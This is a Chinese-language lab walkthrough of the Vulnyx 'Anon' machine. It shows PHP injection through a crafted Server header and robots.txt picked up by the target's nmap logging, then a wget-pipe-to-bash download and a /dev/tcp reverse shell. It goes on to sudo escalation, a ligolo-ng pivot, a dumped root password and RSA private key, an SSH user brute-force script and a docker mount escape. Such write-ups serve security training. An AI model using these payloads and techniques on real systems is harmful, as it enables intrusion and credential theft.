---
date: 2025-02-05T19:52:07+08:00
title : 'Vulnyx-Anon'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sVC -O 192.168.1.56 -p 22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u4 (protocol 2.0)
| ssh-hostkey:
|   256 a9:a8:52:f3:cd:ec:0d:5b:5f:f3:af:5b:3c:db:76:b6 (ECDSA)
|_  256 73:f5:8e:44:0c:b9:0a:e0:e7:31:0c:04:ac:7e:ff:fd (ED25519)
80/tcp open  http    Apache httpd 2.4.62 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.62 (Debian)
MAC Address: 08:00:27:28:27:65 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ feroxbuster --url http://192.168.1.56/ --wordlist /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt --extensions php,txt,zip,html
404      GET        9l       31w      274c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       28w      277c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET       25l      127w    10359c http://192.168.1.56/icons/openlogo-75.png
200      GET      368l      933w    10701c http://192.168.1.56/index.html
200      GET      368l      933w    10701c http://192.168.1.56/
301      GET        9l       28w      328c http://192.168.1.56/Anonymous-Connections => http://192.168.1.56/Anonymous-Connections/
200      GET      357l      810w    55475c http://192.168.1.56/Anonymous-Connections/anonymous.jpg
200      GET       98l      195w     2426c http://192.168.1.56/Anonymous-Connections/index.php
301      GET        9l       28w      336c http://192.168.1.56/Anonymous-Connections/victims => http://192.168.1.56/Anonymous-Connections/victims/
```

进行扫描之后可以看到

```text
$ curl 'http://192.168.1.56/Anonymous-Connections/victims/192.168.1.32.log'
Starting Nmap 7.93 ( https://nmap.org ) at 2025-02-06 02:26 UTC
Nmap scan report for 192.168.1.32
Host is up (0.0068s latency).
Not shown: 499 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.9p1 Debian 3 (protocol 2.0)
| ssh-hostkey:
|   256 803ca3303fe45945ce8ebca4469ef3cf (ECDSA)
|_  256 80b745fd345092c0204d2cb58a3e49c4 (ED25519)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

方案一、(与二同理，未进行复现)

```text
$ cat exp.py
from flask import Flask, make_response
app = Flask(__name__)
@app.route('/')
def index():
    response = make_response("<?php system('wget 192.168.1.32:8000/1.php');?>")
    response.headers['Server'] = '<?php phpinfo();?>'
    return response
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=83)dd
```

方案二、

```text
$ cat robots.txt
User-agent: *
Disallow: <?php system("id");?>
$ python3 -m http.server 80
```

然后去扫描 192.168.1.32

```text
$ curl 'http://192.168.1.56/Anonymous-Connections/victims/192.168.1.32.log'
Starting Nmap 7.93 ( https://nmap.org ) at 2025-02-06 03:03 UTC
Nmap scan report for 192.168.1.32
Host is up (0.0078s latency).
Not shown: 498 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.9p1 Debian 3 (protocol 2.0)
| ssh-hostkey:
|   256 803ca3303fe45945ce8ebca4469ef3cf (ECDSA)
|_  256 80b745fd345092c0204d2cb58a3e49c4 (ED25519)
80/tcp open  http    SimpleHTTPServer 0.6 (Python 3.12.8)
| http-robots.txt: 1 disallowed entry
|_uid=1000(hacktivist) gid=1000(hacktivist) groups=1000(hacktivist),27(sudo)
|_http-server-header: SimpleHTTP/0.6 Python/3.12.8
|_http-title: Directory listing for /
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.45 seconds

$ cat exp.sh
bash -c "bash -i >& /dev/tcp/192.168.1.32/1234 0>&1"
$ cat robots.txt
User-agent: *
<?php system("wget -O - http://192.168.1.32/exp.sh|bash");?>
```

wget -O - http://192.168.1.32/exp.sh|bash 下载文件  |bash 表示将下载的内容通过管道传递给 bash 执行。

扫描本机 IP

```text
$ curl 'http://192.168.1.56/Anonymous-Connections/victims/192.168.1.32.log'
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.56] 35198
hacktivist@debian1:/var/www/html/Anonymous-Connections/victims$ id
uid=1000(hacktivist) gid=1000(hacktivist) groups=1000(hacktivist),27(sudo)

hacktivist@debian1:/var/www/html/Anonymous-Connections/victims$ ls
100.100.100.100.log  127.0.0.0.log  127.0.0.1.log  192.168.1.32.log
hacktivist@debian1:/var/www/html/Anonymous-Connections/victims$ sudo -l
Matching Defaults entries for hacktivist on debian1:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    use_pty

User hacktivist may run the following commands on debian1:
    (ALL : ALL) NOPASSWD: ALL
hacktivist@debian1:/var/www/html/Anonymous-Connections/victims$ sudo su
root@debian1:~# ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
7: eth0@if8: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether 02:42:ac:11:00:02 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 172.17.0.2/16 brd 172.17.255.255 scope global eth0
       valid_lft forever preferred_lft forever
9: eth1@if10: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether 02:42:0a:0a:0a:0a brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 10.10.10.10/24 brd 10.10.10.255 scope global eth1
       valid_lft forever preferred_lft forever

root@debian1:~# nmap -sP 10.10.10.10/24
Starting Nmap 7.93 ( https://nmap.org ) at 2025-02-06 03:18 UTC
Nmap scan report for 10.10.10.1
Host is up (0.000046s latency).
MAC Address: 02:42:43:B9:65:87 (Unknown)
Nmap scan report for debian2.private (10.10.10.20)
Host is up (0.000043s latency).
MAC Address: 02:42:0A:0A:0A:14 (Unknown)
Nmap scan report for debian1 (10.10.10.10)
Host is up.
Nmap done: 256 IP addresses (3 hosts up) scanned in 1.91 seconds

root@debian1:~# nmap -sVC -p 2222 10.10.10.20
Starting Nmap 7.93 ( https://nmap.org ) at 2025-02-06 03:20 UTC
Nmap scan report for debian2.private (10.10.10.20)
Host is up (0.000064s latency).

PORT     STATE SERVICE VERSION
2222/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u4 (protocol 2.0)
| ssh-hostkey:
|   256 39b4417103f9114efe67d53ab63e4ceb (ECDSA)
|_  256 e133f35557dd7df76fdfdeea5cb7263d (ED25519)
MAC Address: 02:42:0A:0A:0A:14 (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 1.10 seconds

root@debian1:~# cat .bash_history
echo 'root:$uP3r_$3cUr3_D0ck3r' | chpasswd
cd
nano .bash_history
exit

$ sudo ip tuntap add mode tun lig
$ sudo ip link set lig up
$ sudo ip route add 10.10.10.0/24 dev lig

$ ./proxy -selfcert
WARN[0000] Using default selfcert domain 'ligolo', beware of CTI, SOC and IoC!
WARN[0000] Using self-signed certificates
ERRO[0000] Certificate cache error: acme/autocert: certificate cache miss, returning a new certificate
WARN[0000] TLS Certificate fingerprint for ligolo is: 319AF99F4A62EA0CD21C379E9C3AE32D1EF3C93EED03032602B8AA58DDBD6E68
INFO[0000] Listening on 0.0.0.0:11601

root@debian1:~# ./agent -connect 192.168.1.32:11601 -ignore-cert
WARN[0000] warning, certificate validation disabled
INFO[0000] Connection established                        addr="192.168.1.32:11601"

ligolo-ng » INFO[0094] Agent joined.                                 id=af51b56d-5d8d-40ca-b78f-47b72192e252 name=root@debian1 remote="192.168.1.56:42968"
ligolo-ng » session
? Specify a session : 1 - root@debian1 - 192.168.1.56:42968 - af51b56d-5d8d-40ca-b78f-47b72192e252
[Agent : root@debian1] » start --tun lig
[Agent : root@debian1] » INFO[0159] Starting tunnel to root@debian1 (af51b56d-5d8d-40ca-b78f-47b72192e252)

$ ssh root@10.10.10.20 -p 2222
root@10.10.10.20's password:$uP3r_$3cUr3_D0ck3r
root@debian2:~# id
uid=0(root) gid=0(root) groups=0(root)

root@debian2:~# cat .ssh/id_rsa
-----BEGIN RSA PRIVATE KEY-----
MIIEpQIBAAKCAQEAka2UWifZhkBCszlEWwhay91iCnRKXAlPkYRCrIYx2K8ElWv7
...
aTJl/gt09UodQhCNTmjYGByTkzGPH5c01HVhWfompn3GmK3jKwTbrUYh+P13Q1vn
A6j+O3UaX0P8w4seXeGyU2DA9iWCkwiKUUb4nj5IWt50Khmjv7BaXog=
-----END RSA PRIVATE KEY-----
```

存到本地

```text
$ cat brute_user.sh
#!/bin/bash

RED="\e[91m"
GREEN="\e[92m"
WHITE="\e[97m"
USERS=$(</usr/share/seclists/Usernames/Names/names.txt)
RHOST="192.168.1.56"
chmod 600 id_rsa
ssh-keygen -f ~/.ssh/known_hosts -R $RHOST

for USER in $USERS; do
 timeout 0.5 ssh -i id_rsa $USER@$RHOST -x id &>/dev/null
  if [ $? -eq 0 ]; then
    echo -e "$GREEN[+] User $USER is valid"
    exit
  else
    echo -e "$RED[-]$WHITE User $USER is invalid"
    sleep 0.1
  fi
done

$ ssh alfredo@192.168.1.56 -i id_rsa
alfredo@anon:~$ id
uid=1000(alfredo) gid=1000(alfredo) grupos=1000(alfredo),109(docker)

alfredo@anon:~$ cat user.txt
af13f20ce2fb4266b4d381cf8f60f85f

alfredo@anon:~$ docker images
REPOSITORY   TAG       IMAGE ID       CREATED        SIZE
debian2      latest    8862ed54f766   41 hours ago   117MB
debian1      latest    62c15a42ee05   41 hours ago   117MB
debian       latest    18f9bd665a29   3 days ago     117MB
alfredo@anon:~$ docker run -v /:/mnt --rm -it debian:latest chroot /mnt sh
# bash
root@c8c2d452e594:/# id
uid=0(root) gid=0(root) groups=0(root)

root@c8c2d452e594:~# cat root.txt
f3a421bdd1e5119f49c3fda29838cf79
```

代理用完后关闭网卡:

```text
$ sudo ip link set lig down
$ sudo ip tuntap del mode tun name lig
```

---

```text
root@debian2:~# cat .ssh/id_rsa
-----BEGIN RSA PRIVATE KEY-----
MIIEpQIBAAKCAQEAka2UWifZhkBCszlEWwhay91iCnRKXAlPkYRCrIYx2K8ElWv7
Cz6kzzLQhTdgCADpOZGJlsVnHeBUV2b5LoefoSSrcjgpM8g/55V+yUR/VOE46ZjW
yYwMCouvP4jmAQa40fmPCWBvKaMh0DQHBb5yrhS4rmEZdn7v6nyBaArQgCXFlYM9
NMirGtH6cKhKq9fgp2yEDfyvluq2DNZHcMwhPB9mFEOEjQsJ4DlRod0WeFJSVZSy
TCe/2sDRxYGEHsPyMJYs4ruAHInUJIYBCwsPredsEmNrxENjirpp8PjTIpC+kXBE
gLGIcjzunzT2M3L7HMCjGnJ4AV8nzykjkmD9jQIDAQABAoIBAHON3Zx5+ajtNjtW
FKuk/+iwLcGfJxDEbfI+mGijdcysX5Vq9tKfmTml1BOnriwLFPUORbZr1XS0ahJ+
YvAOsoevP7O1arFhiZdYVR6vj9UzZeKd0tpClZaT4KokHFX6EAa2z0gfz22Wsg6m
Bl//BpahZzEjYoBFBmfY5QkzctoCZQRhkTAhR520+oCFiosHGyiH6QCGYsO6WmwQ
7w7cm7rQ/MLNkgenRFUm0PRXrqti2K3kFUnU/Pfb9k4DoUtKSjpvA3kNbH9pIxlN
skbCJJfJeQpalBKwQyGqNkCzH9qMm31ZuLHsp6L73po2rWFIcoeraLhA/5No+S21
+v01t30CgYEA5mtTtslQmR2xhVr69z1lDdaFFaGsUWH5vlIGBvphAQsl2OwUbWk/
7rLy4yhddEYTfyc5xorkRsjmNjNyhMrtYks1ycvtEvCee7NuGHSO0Grzp3MKbAAY
t/gmGMckr9zdcsVVCIshm8PYo4feXClrHMe0MWLv97kcgGWvGLH+4UcCgYEAodnZ
dPL9J/O83kO5zybWlUL4RoIGLdP2axqNxoDju87qKNTKdsrKnmNV5NlQ+VH05eZ/
gQ5ninqFAR0hsvf4AHYmjySwY6S6mGnrXlhYkUE37crHVxdQruvtgUk4cTB0Lbk9
Vg0LoAnCJr96nJSWVcpER/p7/KD1LIcU/4oT9IsCgYEAlCT9NdBJWaiVsj/Ei6GV
j0gVWMsRl2F+yLbD2UixhZI9SzK+D3pT+IxlTVdufotvjZkStGwoSLpyCPca8fXm
mgPxGUVbr4m026OJbX/DMo0RCuAUG0wUmHObSuL+23MNjfUBrvSFLzjD2KBKfsbC
b0aWvAn4bzU89fBqm14VmZECgYEAn1T7+2J+j8cl5lUb5W9hjb1I9vhnptPk4VlZ
utIF30x6PkoFKt7GixhVZZ3+VgM1qOG6Ic2RZsTojMkl9K6iSaoGmaJPtzhirUqQ
d+dXAWAH9CNNDFKajikaPc1cMCm4JY8Xb9AV4q3YoRadWOn5+WjOwWE4j+HQms48
gLhonrMCgYEAthB9GOhxzeX5VEaw91tWhAdD+WNEO9TMN9fsyE9cISddgmBA5ozh
aTJl/gt09UodQhCNTmjYGByTkzGPH5c01HVhWfompn3GmK3jKwTbrUYh+P13Q1vn
A6j+O3UaX0P8w4seXeGyU2DA9iWCkwiKUUb4nj5IWt50Khmjv7BaXog=
-----END RSA PRIVATE KEY-----
```
